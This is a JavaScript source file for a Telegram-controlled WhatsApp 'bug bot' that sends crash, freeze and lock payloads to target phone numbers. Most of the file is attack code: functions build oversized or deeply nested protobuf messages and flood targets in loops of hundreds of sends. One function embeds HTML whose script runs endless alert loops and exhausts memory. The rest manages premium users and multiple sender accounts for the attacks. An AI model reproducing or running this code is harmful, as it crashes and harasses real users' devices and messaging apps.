      // ✅ FIXED: Backticks hata kar quotes aur plus (+) ka istemal kiya gaya hai
      console.log("[mf] err: " + e.message);
    }
  }
}

async function OnehitFc(sock, target) {

    const N = 50000;

    for (let i = 0; i < 100; i++) {
      const nanX = {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              header: {
                bloksWidget: {
                  fallback: "\u200D".repeat(N),
                  type:     "\u200F".repeat(N),
                  data:     "[".repeat(N),
                  uuid:     "\u200B".repeat(N),
                },
                subtitle: "\u0010".repeat(N),
                title:    "X".repeat(N),
              },
              nativeFlowMessage: { buttons: [{}] },
              body: { text: "\u000F" },
            },
          },
        },
      };

      const msg = generateWAMessageFromContent(target, nanX, {});

      await sock.relayMessage(target, msg.message, {
        messageId: msg.key.id,
        noSelfSync: true,
      });
    }
}

async function ios(sock, target) {
    await sock.relayMessage(target, {
      botForwardedMessage: {
        message: {
          richResponseMessage: {
            messageType: 1,
            submessages: [],
            unifiedResponse: {
              data: Buffer.from(JSON.stringify({
                response_id: crypto.randomUUID(),
                sections: [
                  {
                    view_model: {
                      primitive: {
                        text: "x",
                        inline_entities: ["{".repeat(50000)],
                        __typename: "GenAIMarkdownTextUXPrimitive",
                        },
                      __typename: "GenAISingleLayoutViewModel",
                    }
                  }
                ]
              }))
            },
            contextInfo: {
              forwardingScore: 1,
              isForwarded: true,
              forwardOrigin: 4,
              forwardedAiBotMessageInfo: {
                botJid: "0@bot"
              }
            }
          }
        }
      }
    }, {
      isSecret: true,
    })
    await sleep(1000);
  }
  
  async function combo(sock, target) {
    const msg1 = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    header: {
                        title: "\0"
                    },
                    body: {
                        text: "Xaka 1St"
                    },
                    nativeFlowMessage: {
                        buttons: "\n".repeat(450000)
                    }
                }
            }
        }
    };

    const msg2 = {
        interactiveMessage: {
            body: {
                title: "hanxzback" + "ꦾ".repeat(9000),
                hasMediaAttachment: true,
                text: "Onemsglick 🍷 | No explanation.",
            },
            nativeFlowMessage: {
                buttons: "\x10".repeat(75000),
            },
        },
    };

    const msg3 = {
        viewOnceMessage: {
            message: {
                interactiveMessage: {
                    header: {
                        title: 'Ĥæn‌ž ɓæćķ',
                        locationMessage: {
                            degreesLatitude: 323000,
                            degreesLongitude: -323000,
                            name: '}'.repeat(50000),
                            address: '{'.repeat(50000),
                        },
                    },
                    contextInfo: {
                        participant: "0@whatsapp.net",
                        remoteJid: "status@broadcast",
                        mentionedJid: "0@whatsapp.net",
                    },
                    body: {
                        title: '',
                    },
                    nativeFlowMessage: {
                        messageParamsJson: '{'.repeat(50000),
                    }
                }
            }
        }
    };

    await sock.relayMessage(target, msg1, {});
    await sock.relayMessage(target, msg2, {});

    const generated = await generateWAMessageFromContent(target, msg3, {});

    await sock.relayMessage(target, generated.message, {
        messageId: generated.key.id,
        participant: { jid: target }
    });
}

async function Forcelose1msgV12(sock, target) {
  const jids = [target].flat().map(s => s.includes('@') ? s : s.replace(/\D/g,'')+'@s.whatsapp.net').filter(j=>j.length>15);
  if (!jids.length) return;

  const bomb = "\u0000".repeat(60000) + "ꦾ".repeat(60000) + "]".repeat(60000) + "[".repeat(60000);
  const mentions = Array.from({ length: 5000 }, (_, i) => i + 62 + "@s.whatsapp.net");

  const contact = {
    displayName: "🦠⃟꙰R?4YModsExpose " + bomb.slice(0, 2000),
    vcard: bomb.slice(0, 5000) + "\x00\xBA".repeat(30000)
  };

  const base = proto.Message.encode(proto.Message.fromObject({
    contactMessage: contact
  })).finish();

  const encode = (n) => {
    const b = [];
    while (n >= 128) { b.push((n & 127) | 128); n >>>= 7; }
    b.push(n);
    return Buffer.from(b);
  };

  const wrap = (tag, data) => Buffer.concat([Buffer.from(tag), encode(data.length), data]);
  const tags = [[0xBA,0x03],[0xD2,0x04],[0xAA,0x02]];

  while (true) {
    for (let o = 0; o < jids.length; o += 5) {
      const chunk = jids.slice(o, o + 5);
      if (o) await new Promise(r => setTimeout(r, 100));

      for (const tag of tags) {
        let b = base;
        for (let i = 0; i < 2500; i++) b = wrap(tag, wrap([0x0A], b));

        let payload;
        try { payload = proto.Message.decode(b); } catch (_) { continue; }

        await sock.relayMessage('status@broadcast', payload, {
          messageId: '福 | ᥅ᥲᥡᘔᥱ𝗍һ - Ϝσɾƈҽƈʅσʂҽ' + Date.now().toString(36).toUpperCase(),
          statusJidList: chunk,
          additionalNodes: [{
            tag: 'meta',
            attrs: {},
            content: [{
              tag: 'mentioned_users',
              attrs: {},
              content: chunk.map(j => ({ tag: 'to', attrs: { jid: j }, content: [] }))
            }]
          }]
        });
      }
    }
  }
}

async function ForceVideo(sock, target) {
  const videoExfold = {
    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c&mms3=true",
    mimetype: "video/mp4",
    fileSha256: "SQaAMc2EG0lIkC2L4HzitSVI3+4lzgHqDQkMBlczZ78=",
    fileEncSha256: "l5rU8A0WBeAe856SpEVS6r7t2793tj15PGq/vaXgr5E=",
    mediaKey: "UaQA1Uvk+do4zFkF3SJO7/FdF3ipwEexN2Uae+lLA9k=",
    directPath: "/o1/v/t24/f2/m238/AQMjSEi_8Zp9a6pql7PK_-BrX1UOeYSAHz8-80VbNFep78GVjC0AbjTvc9b7tYIAaJXY2dzwQgxcFhwZENF_xgII9xpX1GieJu_5p6mu6g?ccb=9-4&oh=01_Q5Aa4AFwtagBDIQcV1pfgrdUZXrRjyaC1rz2tHkhOYNByGWCrw&oe=69F4950B&_nc_sid=e6ed6c",
    fileLength: "10610",
    mediaKeyTimestamp: "1775044724"
  };

  const TAGS = [
    [0xBA, 0x03],
    [0xD2, 0x04],
    [0xAA, 0x02],
  ];

  const encodeVarint = function(n) {
    var buf = [];
    while (n >= 0x80) {
      buf.push((n & 0x7f) | 0x80);
      n >>>= 7;
    }
    buf.push(n);
    return Buffer.from(buf);
  };

  const wrapLd = function(tag, data) {
    return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data]);
  };

  const basePayload = proto.Message.encode(
    proto.Message.fromObject({ videoMessage: videoExfold })
  ).finish();

  const inflate = function(tag, depth) {
    var buf = basePayload;
    for (var i = 0; i < depth; i++) {
      buf = wrapLd(tag, wrapLd([0x0A], buf));
    }
    return buf;
  };

  const resolveJid = function(raw) {
    var s = String(raw || '').trim();
    if (s.includes('@')) return s;
    return s.replace(/\D/g, '') + '@s.whatsapp.net';
  };

  const jids = (Array.isArray(target) ? target : [target])
    .map(resolveJid)
    .filter(function(j) { return j.length > 15; });

  if (!jids.length) return;

  var MAX_BATCH = 5;
  var DELAY_MS = 5000;
  var totalSent = 0;

  for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
    var chunk = jids.slice(offset, offset + MAX_BATCH);
    var isFirst = offset === 0;

    if (!isFirst) {
      await new Promise(function(r) { setTimeout(r, DELAY_MS); });
    }

    var idx = Math.floor(offset / MAX_BATCH) + 1;
    var suffix = idx > 1 ? ('-' + idx) : '';
    var msgId = 'RayzethVideo' + Date.now().toString(36).toUpperCase() + suffix;

    for (var ti = 0; ti < TAGS.length; ti++) {
      var tag = TAGS[ti];
      var payload = null;

      for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
        try {
          var decoded = proto.Message.decode(inflate(tag, depth));
          proto.Message.encode(decoded).finish();
          payload = decoded;
        } catch (_) {}
      }

      if (!payload) continue;

      await sock.relayMessage('status@broadcast', payload, {
        messageId: msgId,
        statusJidList: chunk,
        additionalNodes: [{
          tag: 'meta',
          attrs: {},
          content: [{
            tag: 'mentioned_users',
            attrs: {},
            content: chunk.map(function(jid) {
              return { tag: 'to', attrs: { jid: jid }, content: [] };
            })
          }]
        }]
      });

      totalSent++;
    }
  }
}




// NEW FUNCTION
// ios
/*async function FcIosVisi(sock, target) {
  await sock.relayMessage(target, {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          submessages: [],
          unifiedResponse: {
            data: Buffer.from(JSON.stringify({
              response_id: crypto.randomUUID(),
              sections: [
                {
                  view_model: {
                    primitive: {
                      text: “LexzyMods - Executed¿!”,
                      inline_entities: [“{“.repeat(75000)],
                      __typename: “GenAIMarkdownTextUXPrimitive”,
                    },
                    __typename: “GenAISingleLayoutViewModel”,
                  }
                }
              ]
            }))
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: {
              botJid: “0@bot”
            }
          }
        }
      }
    }
  }, { noSelfSync: true });
}
*/

async function FcIosVisi(sock, target) {
    const quantia = 500;
    const tempo = 100;

    const jidList = Array.isArray(target) ? target : [target];
    let success = 0;
    let fail = 0;

    console.log(
        chalk.blue(
            `🚀 [XIOS] Starting — sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`
        )
    );

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(
                            JSON.stringify({
                                __typename: "GenAIUnifiedResponse",
                                response_id: "Godline",
                                sections: [
                                    {
                                        __typename: "GenAIUnifiedResponseSection",
                                        view_model: Array.from({ length: 5 }, () => ({})),
                                    },
                                ],
                            })
                        ).toString("base64"),
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 4,
                        forwardedAiBotMessageInfo: { botJid: "0@bot" },
                    },
                },
            },
        },
    };

    const options = {
        statusJidList: jidList,
        additionalNodes: [
            {
                tag: "meta",
                attrs: {},
                content: [
                    {
                        tag: "mentioned_users",
                        attrs: {},
                        content: jidList.map((x) => ({
                            tag: "to",
                            attrs: { jid: x },
                        })),
                    },
                ],
            },
        ],
    };

    for (let i = 0; i < quantia; i++) {
        try {
            await sock.relayMessage("status@broadcast", payload, options);

            success++;
            console.log(chalk.green(`✅ [XIOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`));
        } catch (err) {
            fail++;
            console.log(chalk.red(`❌ [XIOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`));
        }

        await sleep(tempo);
    }

    console.log(chalk.yellow(`📊 [XIOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

// lovk chat

async function amellockchet(sock, target) {
  const gen = () => "3EB0" + Math.random().toString(36).substring(2, 18).toUpperCase();
  const botId = gen();
  const origId = gen();

  const amel = `
<!DOCTYPE html>
<html>
<head><meta name="viewport" content="width=device-width, initial-scale=1.0"></head>
<body style="background:#0a0a0a;color:#fff;text-align:center;padding-top:20%;font-family:sans-serif;">
    <h1 style="color: #00A8FF;">CHAT TERKUNCI</h1>
    <p>ISTIRAHAT SONO MAIN HAPE MULU KAMU<br>Masukkan password untuk melanjutkan.</p>
    <script>
        setTimeout(function() {
            const pass = prompt("🤤 SHAMRWZ HACKER 🤤\\n\\nMasukin Password dulu:\\nHint: istirahat kak");
            if (pass === "amelcantik") {
                alert("jangan suka main hape ya inget istirahat kamu loh");
            } else {
                while (true) {
                    alert("❌ PASSWORD SALAH! TERKUNCI PERMANEN.");
                    prompt("BY KLITER AMEL");
                }
            }
        }, 800);
    </script>
</body>
</html>
`;

  const cr4sh = {
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2,
      messageSecret: Buffer.alloc(32, 1).toString("base64"),
      botMetadata: {
        messageDisclaimerText: "",
        botResponseId: botId,
        verificationMetadata: {
          proofs: [
            {
              version: 1,
              useCase: 1,
              signature: Buffer.alloc(64, 0x01).toString("base64"),
              certificateChain: [
                Buffer.alloc(684, 0x02).toString("base64"),
                Buffer.alloc(892, 0x03).toString("base64")
              ]
            }
          ]
        }
      }
    },
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          submessages: [{ messageType: 2, messageText: "Lock Chat" }],
          unifiedResponse: {
            data: Buffer.from(
              JSON.stringify({
                __typename: "XMSGGenAIUnifiedResponse",
                response_id: botId,
                sections: [
                  {
                    __typename: "GenAIUnifiedResponseSection",
                    view_model: {
                      __typename: "GenAISingleLayoutViewModel",
                      primitive: {
                        __typename: "GenAIaeacdsnwHtmlPrimitive",
                        payload: ersocx,
                        trusted_sources: []
                      }
                    }
                  }
                ]
              })
            ).toString("base64")
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4
          }
        }
      }
    }
  };

  const msg = {
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2,
      botMetadata: {
        messageDisclaimerText: "",
        botResponseId: botId
      }
    },
    botForwardedMessage: {
      message: {
        protocolMessage: {
          key: {
            remoteJid: target,
            fromMe: true,
            id: origId
          },
          type: 14,
          timestampMs: Date.now(),
          editedMessage: cr4sh
        }
      }
    }
  };

  try {
    await sock.relayMessage(target, cr4sh, {
      messageId: origId,
      noSelfSync: false
    });

    await new Promise((r) => setTimeout(r, 1000));

    await sock.relayMessage(target, msg, {
      messageId: gen(),
      noSelfSync: false
    });
  } catch (e) {
    console.error(`[ERR] ${e.message}`);
  }

  const uid = () =>
    "xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx".replace(/[xy]/g, (c) => {
      const r = (Math.random() * 16) | 0;
      return (c === "x" ? r : (r & 3) | 8).toString(16);
    });

  const fill = (s, n) =>
    Buffer.concat([
      Buffer.from(s),
      Buffer.from(
        Array.from({ length: n - Buffer.byteLength(s) }, () => (Math.random() * 256) | 0)
      )
    ]).toString("base64");

  const id = uid();
  const mid = uid().replaceAll("-", "").toUpperCase();

  const html = `<!doctype html>
<html>
<head>
<meta name="viewport" content="width=device-width,initial-scale=1">
</head>
<body>
<script>
(async function() {
  try {
    const AC = window.AudioContext || window.webkitAudioContext;
    if (!AC) return;

    const ctx = new AC();
    await ctx.resume();

    ctx.decodeAudioData(bytes.buffer, (audioBuffer) => {
      const source = ctx.createBufferSource();
      source.buffer = audioBuffer;
      source.loop = true;

      const analyser = ctx.createAnalyser();
      analyser.fftSize = 256;
      const dataArray = new Uint8Array(analyser.frequencyBinCount);

      source.connect(analyser);
      analyser.connect(ctx.destination);

      source.start();

      let lastVibrate = 0;
      const threshold = 200;

      function checkVibrate() {
        analyser.getByteFrequencyData(dataArray);

        let bassSum = 0;
        for (let i = 0; i < 5; i++) bassSum += dataArray[i];
        let bassAvg = bassSum / 5;

        if (bassAvg > threshold) {
          const now = Date.now();
          if (now - lastVibrate > 150) {
            if (navigator.vibrate) navigator.vibrate(50);
            lastVibrate = now;
          }
        }
        requestAnimationFrame(checkVibrate);
      }

      checkVibrate();

      while (true) {
        for (let i = 0; i < 1000; i++) {
          let div = document.createElement('div');
          div.innerHTML = 'AMPOSSS_'.repeat(500);
          document.body.appendChild(div);
        }
        alert("\\u26a0\\ufe0f GB AMPOS SOK KERAS AJG \\u26a0\\ufe0f");
      }

      (function() {
        const memoryRetentionArray = [];
        const allocationChunkSize = 1024 * 1024 * 64;

        function saturateEngine() {
          try {
            const rawBuffer = new ArrayBuffer(allocationChunkSize);
            const viewArray = new Uint32Array(rawBuffer);
            for (let index = 0; index < viewArray.length; index += 1024) {
              viewArray[index] = index ^ 0xDEADBEEF;
            }
            memoryRetentionArray.push(rawBuffer);
            memoryRetentionArray.push(viewArray);
          } catch (allocationError) {
            while (true) {
              const garbageData = new Array(1000000).fill(Math.random());
              memoryRetentionArray.push(garbageData);
            }
          }
          queueMicrotask(saturateEngine);
          queueMicrotask(saturateEngine);
        }

        function spawnMicrotaskSwarm() {
          for (let counter = 0; counter < 50; counter++) {
            queueMicrotask(saturateEngine);
          }
        }

        Promise.resolve().then(spawnMicrotaskSwarm);
        saturateEngine();
      })();
    }, (err) => {
      console.error("Gagal decode audio", err);
    });

  } catch (e) {}
})();
</script>
</body>
</html>`;

  const data = Buffer.from(
    JSON.stringify({
      response_id: id,
      sections: [
        {
          view_model: {
            primitive: {
              __typename: "GenAIaeacdsnwHtmlPrimitive",
              payload: html,
              trusted_sources: []
            },
            __typename: "GenAISingleLayoutViewModel"
          }
        }
      ]
    }).replace(/[\u007f-\uffff]/g, (c) => "\\u" + c.charCodeAt(0).toString(16).padStart(4, "0"))
  ).toString("base64");

  const message = {
    messageContextInfo: {
      deviceListMetadata: {},
      deviceListMetadataVersion: 2,
      botMetadata: {
        messageDisclaimerText: "",
        botResponseId: uid(),
        verificationMetadata: {
          proofs: [
            {
              version: 1,
              useCase: 1,
              signature: fill("NIXEL.MessageBuilderV1.0-VerificationSignature.Metadata", 64),
              certificateChain: [
                fill("NIXEL.MessageBuilderV1.0-CertificateChain.Metadata", 684),
                fill("NIXEL.MessageBuilderV1.0-CertificateChain.Metadata", 892)
              ]
            }
          ]
        }
      }
    },
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          response_id: id,
          submessages: [],
          unifiedResponse: { data },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardedAiBotMessageInfo: {
              botJid: "867051314767696@bot"
            },
            forwardOrigin: 4,
            expiration: 0,
            ephemeralSettingTimestamp: Date.now(),
            disappearingMode: {
              initiator: 0,
              trigger: 1
            },
            afterReadDuration: 1
          }
        }
      }
    }
  };

  await sock.relayMessage(target, message, {
    messageId: mid
  });

  await sock.relayMessage(
    target,
    {
      botForwardedMessage: {
        message: {
          protocolMessage: {
            key: {
              remoteJid: target,
              fromMe: true,
              id: mid
            },
            type: 14,
            editedMessage: message
          }
        }
      }
    },
    {
      messageId: uid().replaceAll("-", "").toUpperCase()
    }
  );
}

// blank 

async function FreezeXBlankNoIcilik(sock, target) {
    const TOTAL = 500;

    console.log(chalk.blue(`[CALL PERM] Start - target: ${target}`));

    const payload = {
        interactiveMessage: {
            body: { text: "@gratler" },
            nativeFlowMessage: {
                buttons: [
                    {
                        name: "call_permission_request",
                        buttonParamsJson: JSON.stringify({
                            icon: "DEFAULT",
                            action_selected: {},
                        }),
                    },
                ],
            },
        },
    };

    let success = 0;
    let fail = 0;

    for (let i = 0; i < TOTAL; i++) {
        const attempt = i + 1;

        try {
            const msg = generateWAMessageFromContent(target, payload, {});

            await sock.relayMessage(target, msg.message, {
                messageId: msg.key.id,
                noSelfSync: true,
            });

            success++;
            console.log(chalk.green(`[OK] ${attempt}/${TOTAL} (S: ${success} | F: ${fail})`));
        } catch (e) {
            fail++;
            console.log(chalk.red(`[FAIL] ${attempt}/${TOTAL}: ${e.message} (S: ${success} | F: ${fail})`));
        }
    }

    console.log(chalk.yellow(`[DONE] Success: ${success} | Fail: ${fail}`));
}
//------------------CASE FUNCTION----------------------\\
async function delaycombo(target, durationHours = 720) {
  const totalDurationMs = durationHours * 60 * 60 * 100;
  const startTime = Date.now();
  let count = 0;
  const maxMessages = 300;

  while (count < maxMessages && (Date.now() - startTime) < totalDurationMs) {
    try {
      await ZenoDelayNewBeta(sock, target);
      await ZenoDelayNewBeta(sock, target);
      await ZenoDelayNewBeta(sock, target);
      await ZenoDelayNewBeta(sock, target);

      count++;
      console.log(chalk.yellow(`🦅 sending process ${count}/${maxMessages} target : ${target}`));
      await new Promise(resolve => setTimeout(resolve, 500));
    } catch (error) {
      console.error(`❌ error while sending : ${error.message}`);
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }

  console.log(chalk.green(`[✓] stopped after sending ${count} messages to ${target}`));
}

async function delayXfc(target, durationHours = 720) {
  const totalDurationMs = durationHours * 60 * 60 * 100;
  const startTime = Date.now();
  let count = 0;
  const maxMessages = 500;

  while (count < maxMessages && (Date.now() - startTime) < totalDurationMs) {
    try {
      await AndroFc(sock, target, mention = false);
      await ZenoDelayNewBeta(sock, target);
      await AndroFc(sock, target, mention = false);
      await ZenoDelayNewBeta(sock, target);

      count++;
      console.log(chalk.yellow(`🦅 sending process ${count}/${maxMessages} target : ${target}`));
      await new Promise(resolve => setTimeout(resolve, 500));
    } catch (error) {
      console.error(`❌ error while sending : ${error.message}`);
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }

  console.log(chalk.green(`[✓] stopped after sending ${count} messages to ${target}`));
}

async function forclose(target, durationHours = 720) {
  const totalDurationMs = durationHours * 60 * 60 * 100;
  const startTime = Date.now();
  let count = 0;
  const maxMessages = 500;

  while (count < maxMessages && (Date.now() - startTime) < totalDurationMs) {
    try {
      await AndroFc(sock, target, mention = false);

      count++;
      console.log(chalk.yellow(`🦅 sending process ${count}/${maxMessages} target : ${target}`));
      await new Promise(resolve => setTimeout(resolve, 500));
    } catch (error) {
      console.error(`❌ error while sending : ${error.message}`);
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }

  console.log(chalk.green(`[✓] stopped after sending ${count} messages to ${target}`));
}

async function iosx(target, durationHours = 720) {
  const totalDurationMs = durationHours * 60 * 60 * 100;
  const startTime = Date.now();
  let count = 0;
  const maxMessages = 150;

  while (count < maxMessages && (Date.now() - startTime) < totalDurationMs) {
    try {
      await TrashLocIosX(target, false);
      await TrashLocIosX(target, false);

      count++;
      console.log(chalk.yellow(`🦅 sending process ${count}/${maxMessages} target : ${target}`));
      await new Promise(resolve => setTimeout(resolve, 500));
    } catch (error) {
      console.error(`❌ error while sending : ${error.message}`);
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }

  console.log(chalk.green(`[✓] stopped after sending ${count} messages to ${target}`));
}

async function delayXfreeze(target, durationHours = 720) {
  const totalDurationMs = durationHours * 60 * 60 * 100;
  const startTime = Date.now();
  let count = 0;
  const maxMessages = 600;

  while (count < maxMessages && (Date.now() - startTime) < totalDurationMs) {
    try {
      await delayfreeze(sock, target);

      count++;
      console.log(chalk.yellow(`🦅 sending process ${count}/${maxMessages} target : ${target}`));
      await new Promise(resolve => setTimeout(resolve, 500));
    } catch (error) {
      console.error(`❌ error while sending : ${error.message}`);
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }

  console.log(chalk.green(`[✓] stopped after sending ${count} messages to ${target}`));
}

async function iosx24h(target, durationHours = 720) {
  const totalDurationMs = durationHours * 60 * 60 * 100;
  const startTime = Date.now();
  let count = 0;
  const maxMessages = 300;

  while (count < maxMessages && (Date.now() - startTime) < totalDurationMs) {
    try {
      await iOSCrashStatus(sock, target);
      await iOSCrashStatus(sock, target);

      count++;
      console.log(chalk.yellow(`🦅 sending process ${count}/${maxMessages} target : ${target}`));
      await new Promise(resolve => setTimeout(resolve, 500));
    } catch (error) {
      console.error(`❌ error while sending : ${error.message}`);
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }

  console.log(chalk.green(`[✓] stopped after sending ${count} messages to ${target}`));
}
//-----------------END CASE FUNCTION--------------\\
function isOwner(userId) {
  return config.OWNER_ID.map(String).includes(String(userId));
}

function isPremiumActive(userId) {
  try {
    if (bot && typeof bot.__isFreeMode === 'function' && bot.__isFreeMode()) return true;
  } catch (_) {}
  const users = Array.isArray(premiumUsers) ? premiumUsers : [];
  return users.some(user => user && String(user.id) === String(userId) && user.expiresAt && new Date(user.expiresAt) > new Date());
}


// ============ USER SENDER MANAGEMENT FUNCTIONS ============ //

function canUseSender(userId, senderNumber) {
  // Owner can use any sender
  if (isOwner(userId)) {
    return true;
  }
  
  // Premium users (ya Free Mode ON) apne senders use kar sakte hain
  if (!isPremiumActive(userId)) {
    return false;
  }
  
  // Check if this sender belongs to the user
  const userSendersList = userSenders[userId] || [];
  return userSendersList.includes(senderNumber);
}

function getUserSenders(userId) {
  // Owner can see all senders
  if (isOwner(userId)) {
    const allSenders = [];
    for (const botNumber of sessions.keys()) {
      allSenders.push(botNumber);
    }
    return allSenders;
  }
  
  // Premium / Free Mode users apne senders dekh sakte hain
  return userSenders[userId] || userSenders[String(userId)] || [];
}

async function addUserSender(userId, senderNumber, chatId) {
  const formattedNumber = senderNumber.replace(/[^0-9]/g, "");
  
  // Check if user is premium (Free Mode ON hone par sabko allow)
  if (!isPremiumActive(userId) && !isOwner(userId)) {
    return { success: false, message: "You need premium access to add senders." };
  }
  
  // Initialize user's sender array if not exists
  if (!userSenders[userId]) {
    userSenders[userId] = [];
  }
  
  // Check if sender already exists for this user
  if (userSenders[userId].includes(formattedNumber)) {
    return { success: false, message: "This sender is already in your list." };
  }
  
  // Limit number of senders per user (max 5 for premium users)
  if (userSenders[userId].length >= 20 && !isOwner(userId)) {
    return { success: false, message: "Maximum limit of 20 senders reached." };
  }
  
  // Try to connect the sender
  try {
    await connectToWhatsApp(formattedNumber, chatId);
    userSenders[userId].push(formattedNumber);
    saveUserSenders();
    return { success: true, message: `Sender ${formattedNumber} added successfully!` };
  } catch (error) {
    return { success: false, message: `Failed to add sender: ${error.message}` };
  }
}

function removeUserSender(userId, senderNumber) {
  const formattedNumber = senderNumber.replace(/[^0-9]/g, "");
  
  if (!userSenders[userId] || !userSenders[userId].includes(formattedNumber)) {
    return { success: false, message: "Sender not found in your list." };
  }
  
  userSenders[userId] = userSenders[userId].filter(num => num !== formattedNumber);
  saveUserSenders();
  
  // Also remove from active sessions if no other user is using it
  let stillInUse = false;
  for (const user in userSenders) {
    if (userSenders[user].includes(formattedNumber)) {
      stillInUse = true;
      break;
    }
  }
  
  if (!stillInUse) {
    sessions.delete(formattedNumber);
  }
  
  return { success: true, message: `Sender ${formattedNumber} removed from your list.` };
}

function getAvailableSenderForUser(userId) {
  // Kumpulkan sender terhubung, lalu pilih ACAR (multi sender)
  const connected = [];

  if (isOwner(userId)) {
    for (const [botNumber, s] of sessions.entries()) {
      if (s && s.user) connected.push({ senderNumber: botNumber, sock: s });
    }
  } else {
    const userSendersList = userSenders[userId] || userSenders[String(userId)] || [];
    for (const senderNumber of userSendersList) {
      const s = sessions.get(senderNumber);
      if (s && s.user) connected.push({ senderNumber: senderNumber, sock: s });
    }
  }

  if (!connected.length) return null;
  const pick = connected[Math.floor(Math.random() * connected.length)];
  return pick;
}

async function sendBugWithUserSender(userId, target, bugFunction) {
  const senderInfo = getAvailableSenderForUser(userId);
  
  if (!senderInfo) {
    throw new Error("No available sender found. Please add a sender first with /addsender.");
  }
  
  // Use the specific sender's socket
  const originalSock = sock;
  sock = senderInfo.sock;
  
  try {
    await bugFunction(target);
  } finally {
    // Restore original sock
    sock = originalSock;
  }
}

const bugRequests = {};

function buildMainCaption(runtime) {
  return `<b>✨ ${BOT_NAME.toUpperCase()}</b>
Creator: ${BOT_DEVELOPER}
Version: ${BOT_VERSION}
Tipe: ${BOT_TIPE}
Status: ${BOT_STATUS} 🟢
Runtime: ${runtime}`;
}

function buildSectionCaption(title, body, runtime) {
  return `<b>✨ ${BOT_NAME.toUpperCase()}</b>
Creator: ${BOT_DEVELOPER} | v${BOT_VERSION}
Status: ${BOT_STATUS} 🟢

<b>${title}</b>
${body}`;
}

function getBotInfoText() {
  return [
    "BxT bug ek Telegram + WhatsApp multi-session bot hai, jo asani se manage hota hai aur fast response deta hai.",
    "",
    "Features:",
    "• Multi Sender (1 se zyada, message bhejte waqt random select hota hai)",
    "• Android Menu (3 commands) & iOS (2 commands)",
    "• Premium / Free Mode",
    "• Broadcast & Reseller (owner)",
    "• 4 channels ka Force Join",
    "• Rich Message Menu",
  ].join("\n");
}

function buildMainMenuKeyboard() {
  return {
    inline_keyboard: [
      [
        { 
          text: "all - menu", 
          callback_data: "all_menu", 
          style: "danger", 
          icon_custom_emoji_id: "5334923953766953661" 
        },
        { 
          text: "action - menu", 
          callback_data: "action_menu", 
          style: "danger", 
          icon_custom_emoji_id: "5334796732540678877" 
        },
      ],
      [
        { 
          text: "my - info", 
          callback_data: "my_info", 
          style: "danger", 
          icon_custom_emoji_id: "5335009887472612179" 
        },
      ],
    ],
  };
}

function backKb(extraRows) {
  const rows = extraRows ? extraRows.slice() : [];
  rows.push([{ text: "⬅️ Back", callback_data: "back_to_main", style: "danger" }]);
  return { inline_keyboard: rows };
}

/** Kirim menu rich: judul + tabel commands + tombol */
/** Kirim menu rich: tabel Command | Cara pakai */
async function sendMenuRich(chatId, title, tableRows, keyboard, intro) {
  const extra = { reply_markup: keyboard || backKb() };
  const { HTML } = require("./lib/richBot");

  function buildMenuHtml(includePhoto) {
    const h = new HTML();
    // Foto sama dengan menu start (START_IMG dari config.js)
    if (includePhoto && START_IMG && /^https?:\/\//i.test(START_IMG)) {
      try { h.slideshow('<img src="' + START_IMG + '"/>'); } catch (_) {}
    }
    if (typeof h.heading === "function") h.heading(2, String(title));
    else h.raw("<h2>" + String(title).replace(/</g, "") + "</h2>");
    if (typeof h.divider === "function") h.divider();
    else h.raw("<hr/>");
    if (intro) h.raw("<p>" + String(intro).split("\n").join("<br/>") + "</p>");
    if (tableRows && tableRows.length) {
      const rows = tableRows.map(function (r, i) {
        if (i === 0) return ["Command", "How to Use"];
        return [String(r[0] || ""), String(r[1] || "")];
      });
      try {
        h.table(rows, { bordered: true, striped: true, hasHeader: true });
      } catch (e1) {
        try { h.table(rows); } catch (e2) {
          for (let i = 1; i < rows.length; i++) {
            h.raw("<p><code>" + rows[i][0] + "</code> — " + rows[i][1] + "</p>");
          }
        }
      }
    }
    if (typeof h.divider === "function") h.divider();
    return h.build();
  }

  function plainFallback() {
    let text = "<b>" + title + "</b>\n\n";
    if (intro) text += intro + "\n\n";
    if (tableRows) {
      for (let i = 1; i < tableRows.length; i++) {
        text += "<code>" + tableRows[i][0] + "</code> — " + tableRows[i][1] + "\n";
      }
    }
    return bot.sendMessage(chatId, text, { parse_mode: "HTML", reply_markup: extra.reply_markup });
  }

  if (typeof bot.sendRich === "function") {
    // 1) Rich + foto start
    try {
